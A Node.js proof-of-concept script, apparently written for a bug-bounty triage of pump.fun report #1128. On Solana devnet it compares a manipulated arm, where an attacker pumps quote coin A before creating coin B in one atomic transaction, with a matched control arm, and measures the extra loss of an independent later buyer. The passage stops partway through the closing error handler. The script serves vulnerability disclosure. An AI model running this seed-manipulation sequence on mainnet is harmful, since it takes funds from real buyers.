// 05-independent-buyer-control.cjs
// Cantina pump.fun #1128 triage follow-up experiment. DEVNET ONLY.
// Two matched arms, four fresh wallets (attacker + independent later buyer per arm):
//   MANIPULATED: create A -> attacker pumps A (0.3 SOL) then creates B in same atomic tx -> create B quoted in A (cheap seed)
//                -> attacker buys B with 50e12 A -> later buyer buys A (0.2 SOL), buys B with 100e12 A (same tx)
//                -> attacker sells all B -> buyer sells all B -> both exit A pro-rata (8 interleaved rounds)
//   CONTROL:     create A -> create B quoted in A (baseline seed) -> attacker buys A (0.3 SOL, same size,
//                after B creation) -> identical subsequent steps/sizes/order.
// Only difference between arms: whether the attacker's 0.5 SOL A buy happens BEFORE B creation
// (manipulating B's seed) or AFTER it (control).
// All balances/signatures/fees are printed and saved to JSON. No mainnet, no real funds.
const C = require("./common.cjs");
const IX = require("./ix.cjs");
const { Keypair, PublicKey, SystemProgram, Transaction, TransactionMessage, VersionedTransaction, AddressLookupTableProgram, ComputeBudgetProgram } = require("@solana/web3.js");
const { createCloseAccountInstruction } = require("@solana/spl-token");
const fs = require("fs");
const path = require("path");

const EVID = path.join(__dirname, "..", "evidence-2026-12-17");
fs.mkdirSync(EVID, { recursive: true });
const OUT = path.join(EVID, "05-independent-buyer-control-result.json");
const WALLETS_FILE = path.join(EVID, "throwaway-wallets.json"); // devnet only, chmod 600, never share

const PUMP_SOL = 300_000_000n;      // attacker A buy (pump in manipulated arm)
const BUYER_SOL = 200_000_000n;     // later buyer SOL -> A
const ATK_B_SPEND_A = 50_000_000_000_000n;   // attacker A -> B
const BUYER_B_SPEND_A = 100_000_000_000_000n; // later buyer A -> B
const FUND_ATK = 1_100_000_000;
const FUND_BUYER = 750_000_000;
const EXIT_ROUNDS = 8;

const result = {
  experiment: "independent later buyer + matched unmanipulated control",
  cluster: "devnet",
  rpc: "https://api.devnet.solana.com",
  program: C.PUMP.toBase58(),
  started_at: new Date().toISOString(),
  params: {
    attacker_A_buy_lamports: PUMP_SOL.toString(),
    buyer_SOL_to_A_lamports: BUYER_SOL.toString(),
    attacker_A_to_B: ATK_B_SPEND_A.toString(),
    buyer_A_to_B: BUYER_B_SPEND_A.toString(),
    fund_attacker_lamports: FUND_ATK,
    fund_buyer_lamports: FUND_BUYER,
    exit_rounds: EXIT_ROUNDS,
  },
  txs: [],
  arms: {},
};
function save() { fs.writeFileSync(OUT, JSON.stringify(result, null, 2)); }
function fmt(n) { return Number(n).toLocaleString("en-US"); }
function sol(lamports) { return (Number(lamports) / 1e9).toFixed(9); }

async function txFee(sig) {
  for (let i = 0; i < 10; i++) {
    try {
      const t = await C.connection.getTransaction(sig, { commitment: "confirmed", maxSupportedTransactionVersion: 0 });
      if (t && t.meta) return { fee: t.meta.fee, slot: t.slot };
    } catch {}
    await C.sleep(1000);
  }
  return null;
}

async function send(label, ixs, signers, feePayer) {
  const sig = await C.sendTx(ixs, signers, feePayer, label);
  const { fee, slot } = (await txFee(sig)) || {};
  console.log(`TX ${label}`);
  console.log(`   signature: ${sig}`);
  console.log(`   fee_lamports: ${fee}`);
  result.txs.push({ label, signature: sig, fee_lamports: fee, slot, at: new Date().toISOString() });
  save();
  return sig;
}

async function sendFast(label, ixs, signers, feePayer) {
  const { ComputeBudgetProgram } = require("@solana/web3.js");
  const tx = new Transaction();
  tx.add(ComputeBudgetProgram.setComputeUnitLimit({ units: 800000 }));
  for (const x of ixs) tx.add(x);
  tx.feePayer = feePayer.publicKey;
  const { blockhash } = await C.connection.getLatestBlockhash("confirmed");
  tx.recentBlockhash = blockhash;
  tx.sign(...signers);
  const sig = await C.connection.sendRawTransaction(tx.serialize(), { skipPreflight: false });
  for (let i = 0; i < 300; i++) {
    await C.sleep(200);
    let st; try { st = await C.connection.getSignatureStatus(sig, { searchTransactionHistory: false }); } catch { continue; }
    const v = st && st.value;
    if (v && (v.confirmationStatus === "confirmed" || v.confirmationStatus === "finalized")) {
      if (v.err) throw new Error(`TX FAILED [${label}] sig=${sig} err=${JSON.stringify(v.err)}`);
      const { fee, slot } = (await txFee(sig)) || {};
      console.log(`TX ${label}`); console.log(`   signature: ${sig}`); console.log(`   fee_lamports: ${fee} slot: ${slot}`);
      result.txs.push({ label, signature: sig, fee_lamports: fee, slot, at: new Date().toISOString() }); save();
      return sig;
    }
    if (v && v.err) throw new Error(`TX FAILED [${label}] sig=${sig} err=${JSON.stringify(v.err)}`);
  }
  throw new Error(`TX NOT CONFIRMED [${label}] sig=${sig}`);
}

async function sendV0(label, ixs, signers, feePayer, altAccount) {
  const { blockhash } = await C.connection.getLatestBlockhash("confirmed");
  const msg = new TransactionMessage({
    payerKey: feePayer.publicKey, recentBlockhash: blockhash,
    instructions: [ComputeBudgetProgram.setComputeUnitLimit({ units: 800000 }), ...ixs],
  }).compileToV0Message([altAccount]);
  const tx = new VersionedTransaction(msg);
  tx.sign(signers);
  const raw = tx.serialize();
  console.log(`atomic v0 tx size: ${raw.length} bytes (limit 1232)`);
  const sig = await C.connection.sendRawTransaction(raw, { skipPreflight: false });
  for (let i = 0; i < 300; i++) {
    await C.sleep(200);
    let st; try { st = await C.connection.getSignatureStatus(sig, { searchTransactionHistory: false }); } catch { continue; }
    const v = st && st.value;
    if (v && (v.confirmationStatus === "confirmed" || v.confirmationStatus === "finalized")) {
      if (v.err) throw new Error(`TX FAILED [${label}] sig=${sig} err=${JSON.stringify(v.err)}`);
      const { fee, slot } = (await txFee(sig)) || {};
      console.log(`TX ${label}`); console.log(`   signature: ${sig}`); console.log(`   fee_lamports: ${fee} slot: ${slot}`);
      result.txs.push({ label, signature: sig, fee_lamports: fee, slot, at: new Date().toISOString() }); save();
      return sig;
    }
    if (v && v.err) throw new Error(`TX FAILED [${label}] sig=${sig} err=${JSON.stringify(v.err)}`);
  }
  throw new Error(`TX NOT CONFIRMED [${label}] sig=${sig}`);
}

async function curveHistory(label, mint, allowedSigs) {
  const curve = C.bondingCurvePda(mint);
  const sigs = await C.connection.getSignaturesForAddress(curve, { limit: 50 }, "confirmed");
  const list = sigs.map((x) => x.signature).reverse();
  const withSlots = sigs.map((x) => ({ signature: x.signature, slot: x.slot, err: x.err || null })).reverse();
  const extra = withSlots.filter((x) => !allowedSigs.includes(x.signature));
  console.log(`HISTORY ${label} curve ${curve.toBase58()}: ${list.length} txs, third-party/extra=${extra.length}${extra.length ? " " + extra.map((x) => x.signature + "@" + x.slot).join(",") : ""}`);
  return { curve: curve.toBase58(), signatures: list, with_slots: withSlots, extra };
}

async function snap(label, kp, mintA, mintB) {
  const native = await C.connection.getBalance(kp.publicKey, "confirmed");
  const wsolAta = await C.ata(C.WSOL, kp.publicKey, C.TOKEN_PROGRAM_ID);
  const wsol = await C.tokenBalance(wsolAta);
  const s = { label, wallet: kp.publicKey.toBase58(), native_lamports: native, wsol_lamports: wsol === null ? null : wsol.toString() };
  if (mintA) {
    const aAta = await C.ata(mintA, kp.publicKey, C.TOKEN_2022);
    const a = await C.tokenBalance(aAta);
    s.A_balance = a === null ? null : a.toString();
  }
  if (mintB) {
    const bAta = await C.ata(mintB, kp.publicKey, C.TOKEN_2022);
    const b = await C.tokenBalance(bAta);
    s.B_balance = b === null ? null : b.toString();
  }
  console.log(`BALANCE ${label}: native=${fmt(native)} lamports (${sol(native)} SOL) wsol=${s.wsol_lamports}` +
    (s.A_balance !== undefined ? ` A=${s.A_balance}` : "") + (s.B_balance !== undefined ? ` B=${s.B_balance}` : ""));
  return s;
}

async function runArm(armName, atk, buyer, manipulated) {
  const arm = { manipulated, attacker: atk.publicKey.toBase58(), buyer: buyer.publicKey.toBase58(), steps: {}, snapshots: [] };
  result.arms[armName] = arm;
  console.log(`\n================ ARM: ${armName} (${manipulated ? "MANIPULATED" : "CONTROL"}) ================`);
  console.log(`attacker wallet: ${arm.attacker}`);
  console.log(`later buyer wallet (independent, separate keypair): ${arm.buyer}`);
  arm.snapshots.push(await snap(`${armName} attacker after funding (baseline)`, atk));
  arm.snapshots.push(await snap(`${armName} buyer after funding (baseline)`, buyer));

  const mintA = Keypair.generate();
  const mintB = Keypair.generate();
  arm.mintA = mintA.publicKey.toBase58();
  arm.mintB = mintB.publicKey.toBase58();
  console.log(`mint A (quote coin): ${arm.mintA}`);
  console.log(`mint B (new coin quoted in A): ${arm.mintB}`);
  const buyback = C.BUYBACK[0];

  // Build atomic-tx instructions first (all addresses derivable before mint creation),
  // set up an address lookup table, THEN create A and immediately send the atomic tx.
  // Atomicity prevents any trade between the pump and B creation.
  const cA = await IX.createV2Ix({ mintKp: mintA, name: `QTA-${armName}`, symbol: "QTA", uri: "https://example.com/qta.json", creator: atk.publicKey, user: atk.publicKey });
  const ataA = await IX.ensureAtaIx(mintA.publicKey, atk.publicKey, C.TOKEN_2022, atk.publicKey);
  const buyIx = await IX.buyExactQuoteInV3Ix({ baseMint: mintA.publicKey, quoteMint: C.WSOL, baseProg: C.TOKEN_2022, quoteProg: C.TOKEN_PROGRAM_ID, user: atk.publicKey, spend: PUMP_SOL, minOut: 1n, buyback });
  const cB = await IX.createV2Ix({ mintKp: mintB, name: `NTB-${armName}`, symbol: "NTB", uri: "https://example.com/ntb.json", creator: atk.publicKey, user: atk.publicKey, quote: { mint: mintA.publicKey, tokenProgram: C.TOKEN_2022, curve: cA.curve } });
  const atomicIxs = manipulated ? [ataA.ix, buyIx.ix, cB.ix].filter(Boolean) : [cB.ix, ataA.ix, buyIx.ix].filter(Boolean);
  const altAddresses = [];
  const seen = new Set();
  for (const ix of atomicIxs) {
    for (const k of ix.keys) { const a = k.pubkey.toBase58(); if (!seen.has(a)) { seen.add(a); altAddresses.push(k.pubkey); } }
    const pa = ix.programId.toBase58(); if (!seen.has(pa)) { seen.add(pa); altAddresses.push(ix.programId); }
  }
  let altAddress = null;
  for (let attempt = 0; attempt < 8 && !altAddress; attempt++) {
    const recentSlot = (await C.connection.getSlot("finalized")) - attempt * 3;
    const [altCreateIx, addr] = AddressLookupTableProgram.createLookupTable({ authority: atk.publicKey, payer: atk.publicKey, recentSlot });
    try {
      await sendFast(`${armName} create address lookup table for atomic tx (recentSlot=${recentSlot})`, [altCreateIx], [atk], atk);
      altAddress = addr;
    } catch (e) {
      console.log(`ALT create attempt ${attempt} failed (${e.message.slice(0, 120)}), retrying with another recent slot`);
      await C.sleep(1000);
    }
  }
  if (!altAddress) throw new Error("could not create ALT");
  for (let i = 0; i < altAddresses.length; i += 20) {
    const extendIx = AddressLookupTableProgram.extendLookupTable({ payer: atk.publicKey, authority: atk.publicKey, lookupTable: altAddress, addresses: altAddresses.slice(i, i + 20) });
    await sendFast(`${armName} extend ALT (${Math.min(i + 20, altAddresses.length)}/${altAddresses.length} addresses)`, [extendIx], [atk], atk);
  }
  arm.lookup_table = altAddress.toBase58();
  console.log(`lookup table: ${arm.lookup_table} with ${altAddresses.length} addresses`);
  let altAccount = null;
  for (let i = 0; i < 60; i++) {
    const res = await C.connection.getAddressLookupTable(altAddress, { commitment: "confirmed" });
    if (res && res.value && res.value.state.addresses.length >= altAddresses.length) { altAccount = res.value; break; }
    await C.sleep(500);
  }
  if (!altAccount) throw new Error("ALT not active in time");
  await C.sleep(1000); // ensure a slot boundary after last extend

  // 1. Create A, then wait for the devnet bot cycle: a bot buys ~0.25 SOL of every new
  // SOL-paired coin within ~13 slots and sells it back ~50s later, restoring the curve
  // to baseline. Proceed only when curve is back near baseline and stable, so both arms
  // start from the same A state and no bot trade lands mid-sequence.
  const sigCreateA = await sendFast(`${armName} create A`, [cA.ix], [atk, mintA], atk);
  console.log("waiting for devnet bot buy/sell cycle on A to finish (curve back to baseline + stable)...");
  const waitStart = Date.now();
  let curveA = null, stablePolls = 0, lastVq = null;
  while (true) {
    await C.sleep(3000);
    curveA = await C.fetchCurve(mintA.publicKey);
    const elapsed = Math.round((Date.now() - waitStart) / 1000);
    console.log(`bot-cycle wait ${elapsed}s: A virtual_quote=${curveA.virtual_quote_reserves} real_quote=${curveA.real_quote_reserves} complete=${curveA.complete}`);
    if (curveA.virtual_quote_reserves === lastVq) stablePolls++; else stablePolls = 0;
    lastVq = curveA.virtual_quote_reserves;
    if (elapsed >= 75 && curveA.virtual_quote_reserves <= 301000000n && stablePolls >= 2) break;
    if (elapsed > 300) throw new Error("bot cycle did not settle within 300s - abort arm");
  }
  const histPre = await curveHistory(`${armName} A after bot cycle`, mintA.publicKey, [sigCreateA]);
  arm.steps.A_pre_state = { virtual_quote_reserves_lamports: curveA.virtual_quote_reserves.toString(), virtual_token_reserves: curveA.virtual_token_reserves.toString(), real_quote_reserves_lamports: curveA.real_quote_reserves.toString(), bot_cycle_history: histPre };
  console.log(`A settled at baseline: virtual_quote=${fmt(curveA.virtual_quote_reserves)} lamports (bot txs observed: ${histPre.extra.length})`);
  const preAllowedA = histPre.signatures;

  // 2. ATOMIC: manipulated = pump A then create B; control = create B then buy A. One v0 tx.
  const beforeAtomic = await snap(`${armName} attacker before atomic A-buy/B-create`, atk, mintA.publicKey, mintB.publicKey);
  const sigAtomic = await sendV0(
    `${armName} ATOMIC ${manipulated ? "attacker pumps A 0.3 SOL then creates B quoted in A" : "creates B quoted in A then attacker buys A 0.3 SOL"} (one v0 tx)`,
    atomicIxs, [atk, mintB], atk, altAccount);
  const histA = await curveHistory(`${armName} A after atomic`, mintA.publicKey, [...preAllowedA, sigAtomic]);
  const histB = await curveHistory(`${armName} B after creation`, mintB.publicKey, [sigAtomic]);
  arm.steps.curve_history_after_atomic = { A: histA, B: histB };
  if (histA.extra.length || histB.extra.length) throw new Error("third-party trade contaminated arm after atomic - abort");
  const afterAtomic = await snap(`${armName} attacker after atomic A-buy/B-create`, atk, mintA.publicKey, mintB.publicKey);
  curveA = await C.fetchCurve(mintA.publicKey);
  const curveB0 = await C.fetchCurve(mintB.publicKey);
  arm.steps.attacker_A_buy = { before: beforeAtomic, after: afterAtomic, A_acquired: afterAtomic.A_balance, A_curve_virtual_quote_lamports: curveA.virtual_quote_reserves.toString(), A_curve_virtual_token: curveA.virtual_token_reserves.toString(), A_curve_complete: curveA.complete };
  arm.steps.B_created = {
    initial_virtual_quote_reserves_A: curveB0.initial_virtual_quote_reserves.toString(),
    virtual_quote_reserves_A: curveB0.virtual_quote_reserves.toString(),
    virtual_token_reserves: curveB0.virtual_token_reserves.toString(),
    depth: curveB0.depth, quote_mint: curveB0.quote_mint,
  };
  console.log(`A curve after attacker buy: virtual_quote=${fmt(curveA.virtual_quote_reserves)} lamports complete=${curveA.complete}`);
  console.log(`B SEED initial_virtual_quote_reserves = ${fmt(curveB0.initial_virtual_quote_reserves)} A (depth ${curveB0.depth})`);
  arm._allowedA = [...preAllowedA, sigAtomic];

  // ATAs for B trades
  const atkAtaB = await IX.ensureAtaIx(mintB.publicKey, atk.publicKey, C.TOKEN_2022, atk.publicKey);
  const buybackAtaA = await IX.ensureAtaIx(mintA.publicKey, buyback, C.TOKEN_2022, atk.publicKey);
  const prep = [atkAtaB.ix, buybackAtaA.ix].filter(Boolean);

  // 2. attacker buys B with 50e12 A (cheap allocation in manipulated arm)
  {
    const before = await snap(`${armName} attacker before B buy`, atk, mintA.publicKey, mintB.publicKey);
    const buyB = await IX.buyExactQuoteInV3Ix({ baseMint: mintB.publicKey, quoteMint: mintA.publicKey, baseProg: C.TOKEN_2022, quoteProg: C.TOKEN_2022, user: atk.publicKey, spend: ATK_B_SPEND_A, minOut: 1n, buyback: buybackAtaA.addr });
    await send(`${armName} attacker buys B with 50e12 A (ATA creation bundled)`, [...prep, buyB.ix], [atk], atk);
    const after = await snap(`${armName} attacker after B buy`, atk, mintA.publicKey, mintB.publicKey);
    arm.steps.attacker_B_buy = { A_spent: ATK_B_SPEND_A.toString(), B_received: after.B_balance, before, after };
    console.log(`attacker B received: ${fmt(after.B_balance)} for 50,000,000,000,000 A`);
  }

  // 3. independent later buyer, ATOMIC one tx: create ATAs, SOL -> A (0.2 SOL), A -> B (100e12 A)
  {
    const bAtaA = await IX.ensureAtaIx(mintA.publicKey, buyer.publicKey, C.TOKEN_2022, buyer.publicKey);
    const bAtaB = await IX.ensureAtaIx(mintB.publicKey, buyer.publicKey, C.TOKEN_2022, buyer.publicKey);
    const before = await snap(`${armName} buyer before atomic SOL->A->B`, buyer, mintA.publicKey, mintB.publicKey);
    const buyA = await IX.buyExactQuoteInV3Ix({ baseMint: mintA.publicKey, quoteMint: C.WSOL, baseProg: C.TOKEN_2022, quoteProg: C.TOKEN_PROGRAM_ID, user: buyer.publicKey, spend: BUYER_SOL, minOut: 1n, buyback });
    const buyB = await IX.buyExactQuoteInV3Ix({ baseMint: mintB.publicKey, quoteMint: mintA.publicKey, baseProg: C.TOKEN_2022, quoteProg: C.TOKEN_2022, user: buyer.publicKey, spend: BUYER_B_SPEND_A, minOut: 1n, buyback: buybackAtaA.addr });
    const histPreBuyer = await curveHistory(`${armName} A before buyer`, mintA.publicKey, arm._allowedA);
    arm.steps.curve_history_before_buyer = histPreBuyer;
    if (histPreBuyer.extra.length) throw new Error("third-party A trade before buyer - abort arm");
    const sigBuyer = await sendFast(`${armName} LATER BUYER atomic: buys A with 0.2 SOL then buys B with 100e12 A (one tx)`, [bAtaA.ix, bAtaB.ix, buyA.ix, buyB.ix].filter(Boolean), [buyer], buyer);
    arm._allowedA.push(sigBuyer);
    const after = await snap(`${armName} buyer after atomic SOL->A->B`, buyer, mintA.publicKey, mintB.publicKey);
    const aAcquired = (BigInt(after.A_balance) + BUYER_B_SPEND_A).toString();
    arm.steps.buyer_buys = { A_acquired_for_0_2_SOL: aAcquired, A_spent_on_B: BUYER_B_SPEND_A.toString(), B_received: after.B_balance, before, after };
    console.log(`buyer A acquired for 0.2 SOL: ${fmt(aAcquired)}; B received: ${fmt(after.B_balance)} for 100,000,000,000,000 A`);
    const curveAAfterBuyer = await C.fetchCurve(mintA.publicKey);
    console.log(`A curve after buyer buy: complete=${curveAAfterBuyer.complete} virtual_quote=${fmt(curveAAfterBuyer.virtual_quote_reserves)} real_token=${fmt(curveAAfterBuyer.real_token_reserves)}`);
    if (curveAAfterBuyer.complete) throw new Error("A curve completed - sizing invalid, abort");
    const curveB = await C.fetchCurve(mintB.publicKey);
    arm.steps.B_curve_after_buyer_buy = { virtual_quote_A: curveB.virtual_quote_reserves.toString(), virtual_token: curveB.virtual_token_reserves.toString(), real_token_reserves: curveB.real_token_reserves.toString(), real_quote_A: curveB.real_quote_reserves.toString(), complete: curveB.complete };
    console.log(`B curve after buyer buy: virtual_quote=${fmt(curveB.virtual_quote_reserves)} A real_quote=${fmt(curveB.real_quote_reserves)} A complete=${curveB.complete}`);
  }

  // 4+5. attacker sells all B, then buyer sells all B, bundled in ONE tx (order preserved).
  {
    const atkBefore = await snap(`${armName} attacker before B sell`, atk, mintA.publicKey, mintB.publicKey);
    const buyBefore = await snap(`${armName} buyer before B sell`, buyer, mintA.publicKey, mintB.publicKey);
    const sellAtk = await IX.sellV3Ix({ baseMint: mintB.publicKey, quoteMint: mintA.publicKey, baseProg: C.TOKEN_2022, quoteProg: C.TOKEN_2022, user: atk.publicKey, amount: BigInt(atkBefore.B_balance), minOut: 1n, buyback: buybackAtaA.addr });
    const sellBuy = await IX.sellV3Ix({ baseMint: mintB.publicKey, quoteMint: mintA.publicKey, baseProg: C.TOKEN_2022, quoteProg: C.TOKEN_2022, user: buyer.publicKey, amount: BigInt(buyBefore.B_balance), minOut: 1n, buyback: buybackAtaA.addr });
    await sendFast(`${armName} attacker sells ALL B then LATER BUYER sells ALL B (one tx, in that order)`, [sellAtk.ix, sellBuy.ix], [atk, buyer], atk);
    const atkAfter = await snap(`${armName} attacker after B sell`, atk, mintA.publicKey, mintB.publicKey);
    const buyAfter = await snap(`${armName} buyer after B sell`, buyer, mintA.publicKey, mintB.publicKey);
    arm.steps.attacker_B_sell = { B_sold: atkBefore.B_balance, A_received: (BigInt(atkAfter.A_balance) - BigInt(atkBefore.A_balance)).toString(), before: atkBefore, after: atkAfter };
    arm.steps.buyer_B_sell = { B_sold: buyBefore.B_balance, A_received: (BigInt(buyAfter.A_balance) - BigInt(buyBefore.A_balance)).toString(), before: buyBefore, after: buyAfter };
    console.log(`attacker A received from B sale: ${fmt(arm.steps.attacker_B_sell.A_received)} (spent 50,000,000,000,000 A)`);
    console.log(`buyer A received from B sale: ${fmt(arm.steps.buyer_B_sell.A_received)} (spent 100,000,000,000,000 A)`);
  }

  // 6. both exit A -> SOL pro-rata: EXIT_ROUNDS interleaved chunks in ONE tx.
  {
    const atkA0 = BigInt((await snap(`${armName} attacker before A exit`, atk, mintA.publicKey, mintB.publicKey)).A_balance);
    const buyA0 = BigInt((await snap(`${armName} buyer before A exit`, buyer, mintA.publicKey, mintB.publicKey)).A_balance);
    console.log(`A exit pro-rata ${EXIT_ROUNDS} interleaved rounds in two txs: attacker A=${fmt(atkA0)} buyer A=${fmt(buyA0)}`);
    arm.steps.A_exit = { attacker_A_start: atkA0.toString(), buyer_A_start: buyA0.toString(), rounds: [] };
    const ixs = [];
    let atkSold = 0n, buySold = 0n;
    for (let i = 0; i < EXIT_ROUNDS; i++) {
      const last = i === EXIT_ROUNDS - 1;
      const atkChunk = last ? atkA0 - atkSold : atkA0 / BigInt(EXIT_ROUNDS);
      const buyChunk = last ? buyA0 - buySold : buyA0 / BigInt(EXIT_ROUNDS);
      if (atkChunk > 0n) ixs.push((await IX.sellV3Ix({ baseMint: mintA.publicKey, quoteMint: C.WSOL, baseProg: C.TOKEN_2022, quoteProg: C.TOKEN_PROGRAM_ID, user: atk.publicKey, amount: atkChunk, minOut: 1n, buyback })).ix);
      if (buyChunk > 0n) ixs.push((await IX.sellV3Ix({ baseMint: mintA.publicKey, quoteMint: C.WSOL, baseProg: C.TOKEN_2022, quoteProg: C.TOKEN_PROGRAM_ID, user: buyer.publicKey, amount: buyChunk, minOut: 1n, buyback })).ix);
      atkSold += atkChunk; buySold += buyChunk;
      arm.steps.A_exit.rounds.push({ round: i + 1, attacker_chunk_A: atkChunk.toString(), buyer_chunk_A: buyChunk.toString() });
    }
    const half = Math.ceil(ixs.length / 2);
    const sigExit1 = await sendFast(`${armName} A exit pro-rata rounds 1-4 (one tx)`, ixs.slice(0, half), [atk, buyer], atk);
    const sigExit2 = await sendFast(`${armName} A exit pro-rata rounds 5-8 (one tx)`, ixs.slice(half), [atk, buyer], atk);
    arm._allowedA.push(sigExit1, sigExit2);
    const histFinal = await curveHistory(`${armName} A final`, mintA.publicKey, arm._allowedA);
    arm.steps.curve_history_final = histFinal;
    if (histFinal.extra.length) console.log(`WARNING: third-party A trades landed during arm (see history above); slots vs our txs determine contamination`);
    save();
  }

  // 7. close empty ATAs (recover rent) for both wallets, then final snapshot.
  for (const [role, kp] of [["attacker", atk], ["buyer", buyer]]) {
    const closes = [];
    for (const [mint, prog] of [[mintA.publicKey, C.TOKEN_2022], [mintB.publicKey, C.TOKEN_2022], [C.WSOL, C.TOKEN_PROGRAM_ID]]) {
      const addr = await C.ata(mint, kp.publicKey, prog);
      const info = await C.connection.getAccountInfo(addr, "confirmed");
      if (!info) continue;
      const bal = await C.tokenBalance(addr);
      if (bal === 0n) closes.push(createCloseAccountInstruction(addr, kp.publicKey, kp.publicKey, [], prog));
      else console.log(`${armName} ${role} ATA ${addr.toBase58()} balance ${bal} not closed`);
    }
    if (closes.length) await send(`${armName} ${role} closes ${closes.length} empty ATAs (rent recovery)`, closes, [kp], kp);
  }

  arm.final_attacker = await snap(`${armName} attacker FINAL`, atk, mintA.publicKey, mintB.publicKey);
  arm.final_buyer = await snap(`${armName} buyer FINAL`, buyer, mintA.publicKey, mintB.publicKey);
  const atkFinalTotal = BigInt(arm.final_attacker.native_lamports) + BigInt(arm.final_attacker.wsol_lamports || 0);
  const buyFinalTotal = BigInt(arm.final_buyer.native_lamports) + BigInt(arm.final_buyer.wsol_lamports || 0);
  arm.net_attacker_lamports_vs_funded = (atkFinalTotal - BigInt(FUND_ATK)).toString();
  arm.net_buyer_lamports_vs_funded = (buyFinalTotal - BigInt(FUND_BUYER)).toString();
  console.log(`${armName} NET vs funded (fee+rent inclusive): attacker ${arm.net_attacker_lamports_vs_funded} lamports (${sol(arm.net_attacker_lamports_vs_funded)} SOL), buyer ${arm.net_buyer_lamports_vs_funded} lamports (${sol(arm.net_buyer_lamports_vs_funded)} SOL)`);
  save();
  return arm;
}

async function main() {
  console.log("=== pump.fun #1128 follow-up: independent later buyer + matched control ===");
  console.log("date:", new Date().toISOString());
  console.log("cluster: Solana DEVNET ONLY, rpc https://api.devnet.solana.com");
  console.log("pump program:", C.PUMP.toBase58());
  console.log("params: per arm: create A, wait for devnet bot buy/sell cycle to finish and curve to return to baseline+stable, then attacker A buy 0.3 SOL + B creation in ONE atomic v0 tx via ALT (order differs by arm) | attacker B buy 50e12 A | buyer 0.2 SOL->A then 100e12 A->B | exits: attacker sells B, buyer sells B, pro-rata A exit 8 rounds");
  const funder = C.loadWallet();
  console.log("funder wallet:", funder.publicKey.toBase58(), "SOL:", sol(await C.connection.getBalance(funder.publicKey, "confirmed")));
  const g = C.decodeGlobal((await C.connection.getAccountInfo(C.GLOBAL, "confirmed")).data);
  console.log(`global: max_curve_depth=${g.max_curve_depth} fee_bps=${g.fee_basis_points} creator_fee_bps=${g.creator_fee_basis_points}`);

  const atkM = Keypair.generate(), buyM = Keypair.generate(), atkC = Keypair.generate(), buyC = Keypair.generate();
  // devnet throwaway keys saved 600 for crash recovery only; never printed/shared
  fs.writeFileSync(WALLETS_FILE, JSON.stringify({
    note: "DEVNET throwaway experiment wallets 2026-12-17. Do not share.",
    atkM: Array.from(atkM.secretKey), buyM: Array.from(buyM.secretKey),
    atkC: Array.from(atkC.secretKey), buyC: Array.from(buyC.secretKey),
  }), { mode: 0o600 });
  fs.chmodSync(WALLETS_FILE, 0o600);
  result.wallets = {
    funder: funder.publicKey.toBase58(),
    manipulated_attacker: atkM.publicKey.toBase58(), manipulated_buyer: buyM.publicKey.toBase58(),
    control_attacker: atkC.publicKey.toBase58(), control_buyer: buyC.publicKey.toBase58(),
  };
  console.log("wallets:", JSON.stringify(result.wallets, null, 1));

  // fund all four fresh wallets in one tx
  const fundIxs = [
    SystemProgram.transfer({ fromPubkey: funder.publicKey, toPubkey: atkM.publicKey, lamports: FUND_ATK }),
    SystemProgram.transfer({ fromPubkey: funder.publicKey, toPubkey: buyM.publicKey, lamports: FUND_BUYER }),
    SystemProgram.transfer({ fromPubkey: funder.publicKey, toPubkey: atkC.publicKey, lamports: FUND_ATK }),
    SystemProgram.transfer({ fromPubkey: funder.publicKey, toPubkey: buyC.publicKey, lamports: FUND_BUYER }),
  ];
  await send("fund 4 fresh wallets (attacker 1.1 SOL x2, buyer 0.75 SOL x2)", fundIxs, [funder], funder);

  const manip = await runArm("manipulated", atkM, buyM, true);
  const ctrl = await runArm("control", atkC, buyC, false);

  // analysis
  const seedM = BigInt(manip.steps.B_created.initial_virtual_quote_reserves_A);
  const seedC = BigInt(ctrl.steps.B_created.initial_virtual_quote_reserves_A);
  const analysis = {
    seed_manipulated_A: seedM.toString(),
    seed_control_A: seedC.toString(),
    seed_ratio: Number(seedM) / Number(seedC),
    seed_drop_pct: (1 - Number(seedM) / Number(seedC)) * 100,
    attacker_B_received_manipulated: manip.steps.attacker_B_buy.B_received,
    attacker_B_received_control: ctrl.steps.attacker_B_buy.B_received,
    buyer_B_received_manipulated: manip.steps.buyer_buys.B_received,
    buyer_B_received_control: ctrl.steps.buyer_buys.B_received,
    attacker_A_from_B_sale_manipulated: manip.steps.attacker_B_sell.A_received,
    attacker_A_from_B_sale_control: ctrl.steps.attacker_B_sell.A_received,
    buyer_A_from_B_sale_manipulated: manip.steps.buyer_B_sell.A_received,
    buyer_A_from_B_sale_control: ctrl.steps.buyer_B_sell.A_received,
    net_attacker_manipulated_lamports: manip.net_attacker_lamports_vs_funded,
    net_attacker_control_lamports: ctrl.net_attacker_lamports_vs_funded,
    net_buyer_manipulated_lamports: manip.net_buyer_lamports_vs_funded,
    net_buyer_control_lamports: ctrl.net_buyer_lamports_vs_funded,
    diff_in_diff_attacker_lamports: (BigInt(manip.net_attacker_lamports_vs_funded) - BigInt(ctrl.net_attacker_lamports_vs_funded)).toString(),
    diff_in_diff_buyer_lamports: (BigInt(manip.net_buyer_lamports_vs_funded) - BigInt(ctrl.net_buyer_lamports_vs_funded)).toString(),
  };
  result.analysis = analysis;
  result.finished_at = new Date().toISOString();
  save();
  console.log("\n================ ANALYSIS ================");
  console.log(JSON.stringify(analysis, null, 1));
  console.log(`seed drop: ${analysis.seed_drop_pct.toFixed(2)}%`);
  console.log(`attacker net manipulated ${sol(analysis.net_attacker_manipulated_lamports)} SOL vs control ${sol(analysis.net_attacker_control_lamports)} SOL => manipulation-attributable benefit ${sol(analysis.diff_in_diff_attacker_lamports)} SOL`);
  console.log(`buyer net manipulated ${sol(analysis.net_buyer_manipulated_lamports)} SOL vs control ${sol(analysis.net_buyer_control_lamports)} SOL => manipulation-attributable extra loss ${sol(analysis.diff_in_diff_buyer_lamports)} SOL`);
  console.log("result saved:", OUT);

  // housekeeping AFTER final balances recorded: sweep remaining devnet SOL back to funder
  console.log("\n--- housekeeping sweep back to funder (after final balances above; not part of P/L) ---");
  for (const [role, kp] of [["manipulated attacker", atkM], ["manipulated buyer", buyM], ["control attacker", atkC], ["control buyer", buyC]]) {
    const bal = await C.connection.getBalance(kp.publicKey, "confirmed");
    if (bal > 10000) {
      await send(`sweep ${role} back to funder`, [SystemProgram.transfer({ fromPubkey: kp.publicKey, toPubkey: funder.publicKey, lamports: bal - 5000 })], [kp], kp);
    }
  }
  console.log("funder SOL end:", sol(await C.connection.getBalance(funder.publicKey, "confirmed")));
  save();
  console.log("=== DONE ===");
}

main().catch((e) => {
